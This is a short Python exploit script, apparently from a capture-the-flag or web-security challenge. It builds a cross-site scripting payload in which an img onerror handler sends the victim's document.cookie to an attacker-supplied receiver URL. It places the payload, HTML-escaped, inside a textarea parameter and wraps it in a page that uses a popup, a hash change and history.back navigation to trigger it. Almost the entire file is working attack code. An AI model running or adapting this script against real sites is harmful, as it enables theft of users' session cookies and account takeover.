import sys, urllib.parse, json
app, recv = sys.argv[1], sys.argv[2]
inner = '<img src=x onerror="location=\'%s?c=\'+encodeURIComponent(document.cookie)">' % recv
inner_esc = inner.replace('&','&amp;').replace('<','&lt;').replace('>','&gt;')
content = '<textarea id="input">%s</textarea>' % inner_esc
appurl = app + '?content=' + urllib.parse.quote(content, safe='')
html = """<!doctype html><script>
const APP=%s;
if (window.name==='p') {
  setTimeout(()=>{ opener.location = location.href.split('#')[0] + '#back'; window.close(); }, 2000);
} else if (location.hash==='#back') {
  setTimeout(()=>history.back(), 500);
} else {
  open(location.href.split('#')[0], 'p');
  setTimeout(()=>{ location = APP; }, 300);
}
</script>""" % json.dumps(appurl)
print(html)
